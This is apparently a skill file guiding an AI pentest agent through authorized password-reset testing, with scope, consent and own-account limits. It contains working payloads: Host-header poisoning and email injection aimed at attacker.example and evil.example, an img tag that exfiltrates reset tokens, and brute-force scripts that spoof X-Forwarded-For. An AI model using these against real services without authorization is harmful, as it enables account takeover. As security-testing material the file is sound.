---
id: reset-password
name: Password Reset
description: "Password reset and account-recovery abuse: host-header poisoning, token manipulation taxonomy, email parameter injection, token prediction/brute-force, enumeration, response manipulation and post-reset session persistence."
aliases: [reset-password, password-reset, forgot-password, account-recovery, reset-poisoning]
triggers: [password reset, forgot password, reset token, reset poisoning, host header poisoning, account recovery, reset link, reset email]
route: auth
---

# Password Reset

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any token brute-force / token collector / batch reset > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: token captured, token predicted, cross-account reset, or reset bypass. -->
<!-- No destructive proofs: do not complete a reset on a real victim; use your own two accounts. -->
<!-- High-volume token brute-force: bounded, logged, stop at first hit. -->

## When to use

The application has a password reset / account recovery flow
(`/forgot-password`, `/reset-password`, `/account/recovery`, `/reset`).

Also use when:

- A reset email is sent with a link or a code.
- A reset token is visible in the URL, response body, or email.
- A "change email" or "change password" flow exists (adjacent).
- A reset flow is followed by login (session persistence check).

Out of scope (load the listed skill):

- General login / MFA bypass → `auth-bypass`
- 2FA disable after reset → `2fa-bypass`
- JWT / OAuth token abuse → `api-testing`
- Email enumeration without reset context → `auth-bypass` (enumeration phase)

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- Two accounts you control (A and B), ideally in different tenants.
- Access to the mailbox of A and B (to receive and analyze reset emails).
- A browser you control (Chrome DevTools MCP or manual) for Referer/redirect checks.
- An attacker-controlled server (Collaborator/Interactsh) for host-header poisoning — ask the user first (OOB consent rule).
- Baseline request/response for the reset flow (raw, timestamped).
- Stop condition written: first proof of token capture, prediction, cross-account reset, or bypass, then stop.
- Tool watchdog armed (see below).

## OOB consent rule (mandatory)

If this skill requires a callback server to receive a leaked token:

1. **Ask the user first**, before sending any poisoned request.
2. List the options: **Burp Collaborator**, **Interactsh**, **user's own VPS/domain** (preferred).
3. Only after the user approves a specific domain, record it in `notes/session-bootstrap.md` and proceed.
4. Never self-trigger the domain.
5. Never use a public/shared collaborator without explicit approval.

> Host-header poisoning + Referer leakage both need a callback. Ask before you fire.

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to token collectors, `ffuf` brute-force, Python brute scripts, batch reset senders.

## Phase 0 — Map the reset flow

- [ ] Request a reset for A; capture the request.
- [ ] Receive the email; analyze the link structure.
- [ ] Note: token format, length, character set, expiry, single-use, bound-to-user, bound-to-session.
- [ ] Note: where does the domain in the link come from? (Host header? config? env?)
- [ ] Note: token in query or path?
- [ ] Note: any user-controllable content in the email? (username, display name, tenant)
- [ ] Note: is there a separate verify endpoint?
- [ ] Note: is the reset step followed by login? (session persistence)

## Phase 1 — Host header poisoning

The most common reset vulnerability: the app builds the reset URL from the `Host`
header (or a proxy header) instead of a config value.

### Basic Host override

```http
POST /reset-password HTTP/1.1
Host: attacker.example
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```

If the email link becomes `https://attacker.example/reset?token=TOKEN`, the attacker
captures the token when the victim clicks.

### All override headers (test one at a time)

```text
X-Forwarded-Host: attacker.example
X-Original-Host: attacker.example
X-Forwarded-Server: attacker.example
X-Host: attacker.example
X-HTTP-Host-Override: attacker.example
Forwarded: host=attacker.example
```

- [ ] Confirm which header the app honors (edge vs app layer).
- [ ] One header per request; log every variant.

### Double Host header

```http
Host: target.com
Host: attacker.example
```

- [ ] Some LBs pass the first, some the last; the app may use a different one than the proxy validated.

### Host tricks

```text
Host: target.com:@attacker.example
Host: target.com#@attacker.example
Host: attacker.example/target.com
Host: attacker".com
```

- [ ] HTML injection in the Host header (`Host: attacker">.com`) — only if the email is HTML.

### Absolute URL override

```http
POST https://target.com/reset-password HTTP/1.1
Host: attacker.example
```

- [ ] Some servers use Host for link generation even when the request line has an absolute URL.

### CRLF in URL

```text
/resetPassword?0a%0dHost:attacker.example
```

- [ ] Try in any parameter that the app forwards to a proxy.

## Phase 2 — Token leakage via Referer

If the reset page loads external resources, the token leaks in Referer.

- [ ] Request reset for A; click the link (do not complete).
- [ ] On the reset page, click any external link or let external resources load.
- [ ] Check if Referer to the external domain contains the token.

```bash
curl -s "https://target.com/reset?token=TEST" | grep -oP 'src="https?://[^"]*"' | grep -v "target.com"
```

- [ ] If the reset page loads CDN/analytics/social widgets, the token arrives in their logs.
- [ ] Chain with open redirect or XSS on the reset page if no external resource is present.
- [ ] Cross-ref `reflected-xss` / `dom-xss` for the XSS chain.

## Phase 3 — Token manipulation taxonomy

Every row is one variant. Log every result.

### Use your token on victim's email

```text
POST /reset
email=victim@target.com&token=<YOUR_TOKEN>
```

- [ ] Does the reset succeed? Token not bound to user.

### Remove / null / default

```text
/reset?email=victim@target.com&token=
/reset?email=victim@target.com&token=0000000000
/reset?email=victim@target.com&token=Null
/reset?email=victim@target.com&token=nil
```

### Array of old tokens

```text
/reset?email=victim@target.com&token=[oldtoken1,oldtoken2]
```

### Massive token

```text
/reset?email=victim@target.com&token=<1,000,000-char string>
```

- [ ] Does the server truncate or process the token? 500s are signals, not findings.

### Change 1 char at begin/end

- [ ] Flip the first/last character; does the token still validate? (weak comparison)

### Cross-domain token reuse

- [ ] If the program has multiple domains sharing the reset mechanism, a token from one domain may work on another.

### Token in response body

- [ ] Check the reset response for the token (not just email).

### Method / content-type drift

- [ ] GET vs POST; `application/x-www-form-urlencoded` vs `json` vs `xml`.

## Phase 4 — Email parameter injection

Manipulate the email parameter to receive the reset token at an attacker-controlled address.

### Parameter duplication

```text
email=victim@target.com&email=attacker@evil.example
```

- [ ] Which one wins (first vs last)?
- [ ] Does the backend send to both?

### CRLF injection (Cc/Bcc)

```text
email=victim@target.com%0a%0dcc:attacker@evil.example
email=victim@target.com%0a%0dbcc:attacker@evil.example
email=victim@target.com%0d%0acc:attacker@evil.example
```

- [ ] Only test on your own victim account; never send to a real user.

### Separator injection

```text
email=victim@target.com,attacker@evil.example
email=victim@target.com%20attacker@evil.example
email=victim@target.com|attacker@evil.example
```

### JSON array

```json
{"email": ["victim@target.com", "attacker@evil.example"]}
```

### Subaddress trick

```text
email=victim@target.com@attacker.example
email=victim+attacker@target.com
```

### Unicode / homoglyph

- [ ] `vićtim@gmail.com` normalizes to `victim@gmail.com` on some platforms.
- [ ] Register with the unicode variant; if the app normalizes after lookup but before send → token for attacker's account delivered to victim.
- [ ] Only on your own accounts.

### HTML injection in email

- [ ] If user-controllable content (username, display name) appears in the email, inject HTML to exfiltrate the token:

```html
<img src='https://attacker.example/steal?token=
```

- [ ] The token following this tag in the email is sent as the `img` src.
- [ ] Only on your own account.

### Dangling markup in reset emails

- [ ] Same as above; stop at the first token captured.

## Phase 5 — Token weakness analysis

### Collect tokens

```bash
for i in $(seq 1 20); do
  curl -s -X POST "https://target.com/reset-password" -d "email=testuser@target.com" > /dev/null
  sleep 1
done
```

- [ ] Request 20+ tokens for your test account; compare.

### Entropy

- [ ] Burp Sequencer on the reset token.
- [ ] Check: sequential, timestamp, low entropy, consistent prefix/suffix.

### Common weak patterns

| Pattern | Example | Exploitable? |
| --- | --- | --- |
| Numeric sequential | 1001, 1002, 1003 | Trivially predictable |
| Timestamp-based | base64(userid + timestamp) | Predictable with narrow window |
| MD5(email) | md5(victim@target.com) | Static — compute once, reuse forever |
| MD5(user_id) | md5(123) | Enumerable |
| UUID v1 | 95f6e264-bb00-11ec-... | Timestamp + machine — partially predictable |
| Short random | a3f8 (4 chars) | Brute-forceable |

### Reuse

- [ ] Request reset, capture T1.
- [ ] Request reset again — does T1 still work?
- [ ] Use T1 to reset password — does T1 work again after use?

### Expiration

- [ ] Request reset, wait 2h (or the documented TTL), try token.
- [ ] Tokens should expire within 15–60 minutes; longer = wider attack window.

### Prediction (bounded)

- [ ] If pattern is timestamp/user-id, compute candidate tokens for a narrow window.
- [ ] Only test against your own account.

## Phase 6 — Token brute-force (bounded)

Only when the token space is small (e.g., 4-digit) and there is no lockout.

### Short numeric token

```bash
ffuf -u "https://TARGET/reset-confirm" \
  -X POST \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "token=FUZZ&password=NewPass123" \
  -w <(seq -w 0000 9999) \
  -mc 200,302 \
  -rate 20
```

- [ ] Rate ≤ 20/s; stop at first hit; log every batch.

### Python with rate-limit bypass (bounded)

```python
import requests, random

url = "https://TARGET/reset-confirm"
for token in range(10000):
    headers = {"X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"}
    r = requests.post(url, data={"token": f"{token:04d}", "email": "you@yourdomain.example", "password": "NewPass123!"}, headers=headers)
    if r.status_code == 200 and "success" in r.text.lower():
        print(f"[+] Valid token: {token:04d}")
        break
```

- [ ] Target your own account only.
- [ ] Bounded; stop at first hit; log every batch.

## Phase 7 — Response / redirect manipulation

- [ ] 403 → 200; `{"success":false}` → `{"success":true}`; `{"error":"Invalid token"}` → `{"error":""}`.
- [ ] If the app only checks the response client-side, the password change may succeed.
- [ ] Confirm with a server-side request (login with new password) before claiming.
- [ ] Redirect manipulation: `Location: /reset?error=invalid` → `Location: /dashboard`.

## Phase 8 — Enumeration

- [ ] Differential response: status, size, body, timing.
- [ ] Timing: valid email triggers DB lookup + email send (slower); invalid returns fast.
- [ ] Confirm with 5 repeats before claiming.
- [ ] Cross-ref `auth-bypass` (enumeration phase) for the full oracle.

## Phase 9 — Advanced techniques

### Reset disables 2FA

- [ ] Complete reset on your own account; check if 2FA is still enforced on next login.
- [ ] If disabled → chain with host-header poisoning for full ATO bypassing 2FA.
- [ ] Cross-ref `2fa-bypass`.

### Session persistence after reset

- [ ] Capture your session cookie before reset.
- [ ] Reset password.
- [ ] Replay old session — still valid?
- [ ] If yes → sessions not invalidated on password reset.
- [ ] Cross-ref `auth-bypass` (session lifecycle).

### Old password still works

- [ ] Reset password; try the old password on login.
- [ ] If it works → reset did not invalidate the credential.

### Token bound to session

- [ ] Start reset for A in session 1; complete with B's session.
- [ ] If it completes on B → token not bound to session.

### Reset after email change

- [ ] Request reset for A; change email to B; use old token.
- [ ] If it works → token not invalidated by email change.

### Cross-protocol reset

- [ ] Mobile API accepts a token the web rejects (or vice versa).

### Race / token generation

- [ ] 5 simultaneous requests → same token? (bounded)

## Phase 10 — Chaining (safe)

| Observation | Pivot |
| --- | --- |
| Host header poisoning confirmed | Capture victim's token when they click (your own test account) |
| Token predictable / brute-forceable | Generate/guess valid tokens without victim interaction (your account) |
| Email injection confirmed | Receive tokens for any account (your accounts only) |
| Reset disables 2FA | Chain with token theft for full ATO (your account) |
| Username enumeration | Route to `auth-bypass` for targeted credential attacks |
| Weak tokens + CORS | Route to `cors` to exfiltrate tokens cross-origin |
| XSS on reset page | Route to `reflected-xss` / `dom-xss` to steal tokens |

## High-value signals

- Host header reflected in the reset email link.
- Token reusable, non-expiring, or valid for another account.
- Token not bound to user or session.
- Token predictable (timestamp, sequential, MD5).
- Email parameter injection delivers token to attacker address.
- Reset disables 2FA or leaves old sessions valid.
- Enumeration oracle stable across 5 repeats.

## Evidence

- Exact reset request + raw email (redacted).
- Token format, length, character set, TTL.
- Exact manipulation (header, parameter, payload) and the response.
- For host-header: the poisoned request + the received email + the captured token.
- For brute-force: count, rate, first hit, timing.
- For enumeration: 5 repeats of valid vs invalid.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Host header honored but the app hardcodes the domain in the email config (no poisoning).
- Token leakage only to a domain you do not control.
- Token "reuse" that fails on the second attempt (coincidence).
- Enumeration difference explained by caching or rate limiting.
- Response manipulation the server does not actually trust (confirm next request).
- Reset "disables 2FA" only because 2FA was never enrolled on the test account.
- Old session still valid only because the app uses short-lived session rotation by design.
- Brute-force hit on a token that belongs to your own account.

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `reset_host_header_reflected`,
  `reset_token_referer_leak`, `reset_token_not_bound_to_user`,
  `reset_token_reusable`, `reset_token_weak`, `reset_email_injection`,
  `reset_enables_enumeration`, `reset_bypasses_2fa`,
  `reset_keeps_old_session`, `reset_old_password_valid`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first proof of token capture, prediction, cross-account reset, or bypass.
- No destructive proofs: do not complete a reset on a real victim; use your own two accounts.
- High-volume token brute-force: bounded (≤20/s), logged, stop at first hit.
- Host-header poisoning and Referer leakage use only the user-provided Collaborator.
- OOB consent rule: ask before using any callback server.

## Reporting

Describe the reset flow, the missing check (host header, token binding, token
generation, email validation, expiry, single-use, session invalidation), the
affected users, and the impact. Include the exact request sequence, the token
format, the poisoning header, and the captured-token proof. Recommend: hardcode
the reset domain in config, bind tokens to the user + session, single-use with
short TTL, CSPRNG for token generation, email address validation, per-account
rate limits, and session invalidation on password change.
